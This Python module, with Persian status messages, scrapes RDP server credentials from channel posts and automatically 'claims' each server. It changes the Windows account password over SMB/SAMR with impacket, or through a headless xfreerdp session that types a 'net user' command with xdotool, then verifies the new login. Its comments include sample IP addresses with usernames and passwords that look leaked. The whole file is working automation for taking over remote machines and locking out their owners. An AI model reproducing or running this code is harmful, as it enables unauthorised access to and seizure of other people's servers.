from __future__ import annotations

import asyncio
import ipaddress
import re
import secrets
import shlex
import shutil
import socket
import subprocess
import sys
from dataclasses import dataclass
from pathlib import Path
from typing import Any

# Matches boxed/emoji RDP posts:
# 🌐 104.215.81.154:3389
# 👤 Administrator
# 🔑 r9m%kBeH5MED!S
_BOXED_RDP_RE = re.compile(
    r"🌐\s*(?P<ip>\d{1,3}(?:\.\d{1,3}){3})(?::(?P<port>\d{1,5}))?"
    r"[\s\S]{0,220}?"
    r"👤\s*(?P<user>[^\s\r\n│]+)"
    r"[\s\S]{0,220}?"
    r"🔑\s*(?P<password>[^\s\r\n│]+)"
)

# Matches compact one-line RDP posts:
# 161.33.26.125:3389@WINDOWS/Administrator;nat.ee
# 47.236.100.231:3389@IZLKZV11B66M88Z/Administrator;Ld123456
_COMPACT_RDP_RE = re.compile(
    r"(?P<ip>\d{1,3}(?:\.\d{1,3}){3})(?::(?P<port>\d{1,5}))?"
    r"@(?:(?P<host>[^/\s;]+)/)?(?P<user>[^;\s]+);(?P<password>[^\s]+)"
)

_SAFE_USER_RE = re.compile(r"^[A-Za-z0-9._-]{1,64}$")


@dataclass
class RdpCredential:
    fmt: str
    ip: str
    port: int
    hostname: str
    username: str
    password: str

    @property
    def address(self) -> str:
        return f"{self.ip}:{self.port}"

    def to_dict(self) -> dict[str, Any]:
        return {
            "format": self.fmt,
            "ip": self.ip,
            "port": self.port,
            "address": self.address,
            "hostname": self.hostname,
            "username": self.username,
            "password": self.password,
        }


@dataclass
class ClaimOutcome:
    attempted: bool
    changed: bool
    method: str
    new_password: str
    detail: str


def _is_valid_ipv4_and_port(ip: str, port: int) -> bool:
    try:
        ipaddress.IPv4Address(ip)
    except ValueError:
        return False
    return 1 <= port <= 65535


def generate_strong_rdp_password(length: int = 16) -> str:
    """Generates a Windows-compliant strong password safe for cmd.exe and xdotool."""
    upper = "ABCDEFGHJKLMNPQRSTUVWXYZ"
    lower = "abcdefghijkmnopqrstuvwxyz"
    digits = "23456789"
    symbols = "@#%_-+="
    alphabet = upper + lower + digits + symbols

    mandatory = [
        secrets.choice(upper),
        secrets.choice(lower),
        secrets.choice(digits),
        secrets.choice(symbols),
    ]
    rest = [secrets.choice(alphabet) for _ in range(max(10, length) - len(mandatory))]
    chars = mandatory + rest
    secrets.SystemRandom().shuffle(chars)
    return "".join(chars)


def parse_rdp_credentials(text: str) -> list[RdpCredential]:
    """Extracts IP, port, hostname, username, and password from boxed or compact RDP posts."""
    results: list[RdpCredential] = []
    seen: set[tuple[str, int, str, str]] = set()

    for match in _BOXED_RDP_RE.finditer(text):
        ip = match.group("ip")
        port = int(match.group("port") or 3389)
        if not _is_valid_ipv4_and_port(ip, port):
            continue
        user = match.group("user").strip()
        password = match.group("password").strip()
        key = (ip, port, user, password)
        if key not in seen:
            seen.add(key)
            results.append(
                RdpCredential(
                    fmt="boxed",
                    ip=ip,
                    port=port,
                    hostname="",
                    username=user,
                    password=password,
                )
            )

    for match in _COMPACT_RDP_RE.finditer(text):
        ip = match.group("ip")
        port = int(match.group("port") or 3389)
        if not _is_valid_ipv4_and_port(ip, port):
            continue
        host = (match.group("host") or "").strip()
        user = match.group("user").strip()
        password = match.group("password").strip()
        key = (ip, port, user, password)
        if key not in seen:
            seen.add(key)
            results.append(
                RdpCredential(
                    fmt="compact",
                    ip=ip,
                    port=port,
                    hostname=host,
                    username=user,
                    password=password,
                )
            )

    return results


def _is_port_open(ip: str, port: int, timeout: float = 1.5) -> bool:
    try:
        with socket.create_connection((ip, port), timeout=timeout):
            return True
    except OSError:
        return False


def _resolve_xfreerdp() -> tuple[str | None, str]:
    """Finds xfreerdp3 or xfreerdp binary and returns (binary_path, compatible_tls_flag)."""
    xfreerdp3 = shutil.which("xfreerdp3")
    if xfreerdp3:
        return xfreerdp3, "/tls:seclevel:0"
    xfreerdp2 = shutil.which("xfreerdp")
    if xfreerdp2:
        flag = "/tls:seclevel:0" if "3" in Path(xfreerdp2).name else "/tls-seclevel:0"
        return xfreerdp2, flag
    return None, "/tls:seclevel:0"


def _change_password_via_smb(cred: RdpCredential, new_password: str) -> tuple[bool, str]:
    """Sub-second Windows password change over SMB/SAMR (port 445) using impacket."""
    try:
        from impacket.dcerpc.v5 import samr, transport
    except ImportError:
        return False, "impacket نصب نیست"

    try:
        rpctransport = transport.SMBTransport(
            cred.ip,
            445,
            r"\samr",
            username=cred.username,
            password=cred.password,
        )
        rpctransport.set_connect_timeout(3.0)
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(samr.MSRPC_UUID_SAMR)
        samr.hSamrUnicodeChangePasswordUser2(
            dce,
            "\x00",
            cred.username,
            cred.password,
            new_password,
        )
        dce.disconnect()
        return True, "تغییر رمز زیر ۱ ثانیه از طریق SMB/SAMR (پورت 445)"
    except Exception as exc:
        return False, f"خطای SMB/SAMR: {str(exc)[:140]}"


def _verify_rdp_auth(cred: RdpCredential, password_to_test: str) -> bool:
    """Checks whether xfreerdp +auth-only succeeds with the given password."""
    xfreerdp_bin, tls_flag = _resolve_xfreerdp()
    if not xfreerdp_bin:
        return False
    cmd = [
        xfreerdp_bin,
        f"/v:{cred.address}",
        f"/u:{cred.username}",
        f"/p:{password_to_test}",
        "/cert:ignore",
        tls_flag,
        "+auth-only",
        "/timeout:6000",
    ]
    try:
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=12)
        return proc.returncode == 0
    except Exception:
        return False


def _format_freerdp_failure(raw_stderr: str) -> str:
    cleaned = " ".join((raw_stderr or "").split()).strip()
    upper = cleaned.upper()
    if "AUTHENTICATION_FAILED" in upper or "LOGON_FAILURE" in upper or "0X00000005" in upper:
        return "احراز هویت RDP رد شد (احتمالاً رمز قبلاً عوض شده یا نامعتبر است)"
    if "TLS_CONNECT_FAILED" in upper:
        return "خطای دست‌دهی TLS در اتصال RDP"
    if "CONNECT_FAILED" in upper or "UNABLE TO CONNECT" in upper:
        return "اتصال به پورت RDP برقرار نشد (سرور خاموش یا بسته است)"
    if cleaned:
        return f"احراز هویت/اتصال RDP ناموفق: {cleaned[:150]}"
    return "احراز هویت RDP رد شد (احتمالاً کسی زودتر رمز را عوض کرده یا رمز منقضی است)"


def _change_password_via_headless_rdp(
    cred: RdpCredential,
    new_password: str,
    verify_after: bool = True,
) -> tuple[bool, str]:
    """
    Headless Linux RDP password changer using Xvfb + xfreerdp3/xfreerdp + xdotool.
    Connects without a monitor, waits for FreeRDP window, opens Run (Win+R),
    runs net user, and verifies login.
    """
    if sys.platform == "win32":
        return False, "حالت Headless Xvfb مخصوص سرور لینوکس است"

    if not _SAFE_USER_RE.match(cred.username):
        return False, f"فرمت نام کاربری ناامن رد شد: {cred.username}"

    xvfb_run_bin = shutil.which("xvfb-run")
    xvfb_bin = shutil.which("Xvfb")
    xauth_bin = shutil.which("xauth")
    xfreerdp_bin, tls_flag = _resolve_xfreerdp()
    xdotool_bin = shutil.which("xdotool")

    if not ((xvfb_run_bin or xvfb_bin) and xfreerdp_bin and xdotool_bin):
        return False, "پکیج‌های لینوکس نصب نیستند (نیازمند xvfb، xauth، freerdp3-x11، xdotool)"

    use_xvfb_run = bool(xvfb_run_bin and xauth_bin)

    q_bin = shlex.quote(xfreerdp_bin)
    q_addr = shlex.quote(f"/v:{cred.address}")
    q_user = shlex.quote(f"/u:{cred.username}")
    q_pass = shlex.quote(f"/p:{cred.password}")
    cmd_to_type = f'cmd /c net user {cred.username} "{new_password}"'
    q_type = shlex.quote(cmd_to_type)

    xvfb_setup_block = ""
    if not use_xvfb_run:
        xvfb_setup_block = (
            "DISP_NUM=$((95 + RANDOM % 80))\n"
            'Xvfb :${DISP_NUM} -screen 0 1024x768x16 -nolisten tcp >/dev/null 2>&1 &\n'
            "XVFB_PID=$!\n"
            "sleep 0.6\n"
            'export DISPLAY=:${DISP_NUM}\n'
        )

    bash_script = (
        "set -e\n"
        'LOG_FILE=$(mktemp /tmp/freerdp_XXXXXX.log)\n'
        'XVFB_PID=""\n'
        'RDP_PID=""\n'
        "cleanup() {\n"
        '  [ -n "$RDP_PID" ] && kill "$RDP_PID" 2>/dev/null || true\n'
        '  [ -n "$XVFB_PID" ] && kill "$XVFB_PID" 2>/dev/null || true\n'
        '  rm -f "$LOG_FILE" 2>/dev/null || true\n'
        "}\n"
        "trap cleanup EXIT\n"
        f"{xvfb_setup_block}"
        f"{q_bin} {q_addr} {q_user} {q_pass} "
        f'/cert:ignore {tls_flag} /size:1024x768 /bpp:16 -wallpaper -themes +clipboard /timeout:8000 >"$LOG_FILE" 2>&1 &\n'
        "RDP_PID=$!\n"
        'WIN_ID=""\n'
        "for i in $(seq 1 24); do\n"
        '  if ! kill -0 "$RDP_PID" 2>/dev/null; then\n'
        '    grep -E "ERRCONNECT|ERRINFO|Authentication|failed|error" "$LOG_FILE" | tail -n 3 >&2 || tail -n 3 "$LOG_FILE" >&2 || true\n'
        "    exit 2\n"
        "  fi\n"
        '  WIN_ID=$(xdotool search --onlyvisible --name "FreeRDP" 2>/dev/null | head -n 1 || true)\n'
        '  if [ -z "$WIN_ID" ]; then\n'
        '    WIN_ID=$(xdotool search --onlyvisible --class "xfreerdp" 2>/dev/null | head -n 1 || true)\n'
        "  fi\n"
        '  if [ -n "$WIN_ID" ]; then\n'
        "    break\n"
        "  fi\n"
        "  sleep 0.5\n"
        "done\n"
        'if ! kill -0 "$RDP_PID" 2>/dev/null; then\n'
        '  grep -E "ERRCONNECT|ERRINFO|Authentication|failed|error" "$LOG_FILE" | tail -n 3 >&2 || tail -n 3 "$LOG_FILE" >&2 || true\n'
        "  exit 2\n"
        "fi\n"
        'if [ -n "$WIN_ID" ]; then\n'
        '  xdotool windowactivate --sync "$WIN_ID" 2>/dev/null || true\n'
        "  sleep 1.8\n"
        '  xdotool mousemove --window "$WIN_ID" 512 384 click 1 2>/dev/null || true\n'
        "  sleep 0.3\n"
        "fi\n"
        "xdotool key --clearmodifiers Escape 2>/dev/null || true\n"
        "sleep 0.3\n"
        "xdotool key --clearmodifiers --delay 80 Super_L+r\n"
        "sleep 1.2\n"
        f"xdotool type --clearmodifiers --delay 25 -- {q_type}\n"
        "sleep 0.4\n"
        "xdotool key --clearmodifiers Return\n"
        "sleep 3.0\n"
    )

    run_cmd = [xvfb_run_bin, "-a", "bash", "-c", bash_script] if use_xvfb_run else ["bash", "-c", bash_script]

    try:
        proc = subprocess.run(
            run_cmd,
            capture_output=True,
            text=True,
            timeout=32,
        )
        if proc.returncode == 2:
            return False, _format_freerdp_failure(proc.stderr)
        if proc.returncode != 0:
            err_detail = " ".join((proc.stderr or proc.stdout or "").split()).strip()[:160]
            suffix = f": {err_detail}" if err_detail else ""
            return False, f"خروج غیرعادی Headless RDP با کد {proc.returncode}{suffix}"
    except subprocess.TimeoutExpired:
        return False, "تایم‌اوت Headless RDP (احتمالاً ویندوز هنوز در حال آماده‌سازی دسکتاپ است)"
    except Exception as exc:
        return False, f"خطای Headless RDP: {str(exc)[:140]}"

    if verify_after:
        if _verify_rdp_auth(cred, new_password):
            return True, "تغییر و تایید شد از طریق Headless RDP (پورت 3389)"
        return False, "دستور روی RDP تزریق شد اما تست ورود با رمز جدید تایید نشد"

    return True, "دستور تغییر رمز روی Headless RDP (3389) اجرا شد"


def _claim_single_rdp_sync(
    cred: RdpCredential,
    try_smb_first: bool = True,
    try_rdp_headless: bool = True,
    verify_after: bool = True,
) -> ClaimOutcome:
    new_password = generate_strong_rdp_password(16)
    errors: list[str] = []

    if try_smb_first and _is_port_open(cred.ip, 445, timeout=1.2):
        ok, detail = _change_password_via_smb(cred, new_password)
        if ok:
            return ClaimOutcome(
                attempted=True,
                changed=True,
                method="SMB/SAMR (445)",
                new_password=new_password,
                detail=detail,
            )
        errors.append(detail)
        if "STATUS_LOGON_FAILURE" in detail or "STATUS_ACCOUNT_LOCKED_OUT" in detail:
            return ClaimOutcome(
                attempted=True,
                changed=False,
                method="none",
                new_password="",
                detail=f"{detail} (رمز قبلاً تغییر کرده و نامعتبر است)",
            )

    if try_rdp_headless:
        if not _is_port_open(cred.ip, cred.port, timeout=2.0):
            errors.append(f"پورت {cred.port} بسته یا غیرقابل دسترس است")
        else:
            ok, detail = _change_password_via_headless_rdp(
                cred,
                new_password,
                verify_after=verify_after,
            )
            if ok:
                return ClaimOutcome(
                    attempted=True,
                    changed=True,
                    method="Headless RDP (3389)",
                    new_password=new_password,
                    detail=detail,
                )
            errors.append(detail)

    return ClaimOutcome(
        attempted=True,
        changed=False,
        method="none",
        new_password="",
        detail=" | ".join(errors) if errors else "هیچ روش تغییر رمزی فعال نیست",
    )


async def claim_rdp_server(
    cred: RdpCredential,
    auto_claim: bool = True,
    try_smb_first: bool = True,
    try_rdp_headless: bool = True,
    verify_after: bool = True,
) -> ClaimOutcome:
    """Async wrapper running blocking network/RDP password claim in a worker thread."""
    if not auto_claim:
        return ClaimOutcome(
            attempted=False,
            changed=False,
            method="disabled",
            new_password="",
            detail="تغییر خودکار رمز در channel_rules.json غیرفعال است",
        )

    return await asyncio.to_thread(
        _claim_single_rdp_sync,
        cred,
        try_smb_first,
        try_rdp_headless,
        verify_after,
    )